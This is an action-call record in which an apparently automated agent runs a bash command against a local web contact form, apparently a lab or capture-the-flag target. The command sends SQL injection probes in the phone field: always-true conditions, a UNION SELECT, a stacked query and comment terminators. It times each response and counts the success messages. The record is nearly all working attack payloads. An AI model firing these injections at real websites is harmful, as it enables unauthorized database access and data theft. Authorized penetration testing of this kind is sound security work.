# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"post(){ curl -s -o /tmp/r.txt -w '%{time_total}' -X POST http://127.0.0.1:32867/send.php --data-urlencode \"email=a@b.com\" --data-urlencode \"fullname=t\" --data-urlencode \"phone=$1\" --data-urlencode \"subject=t\"; echo \" | $1\"; grep -c 'Contact sent successfully' /tmp/r.txt; }\npost 123\npost 123' OR '1'='1\npost \"123' OR 1=1 #\"\npost \"1' UNION SELECT 1,2,3 -- \"\npost \"123'; SELECT 1 -- \"\npost \"abc\"\npost \"1 AND 1=1\"\necho '== phone numeric variants =='\npost \"123 OR 1=1\""},"identifier":"curl_phone_sqli_tests"}
```

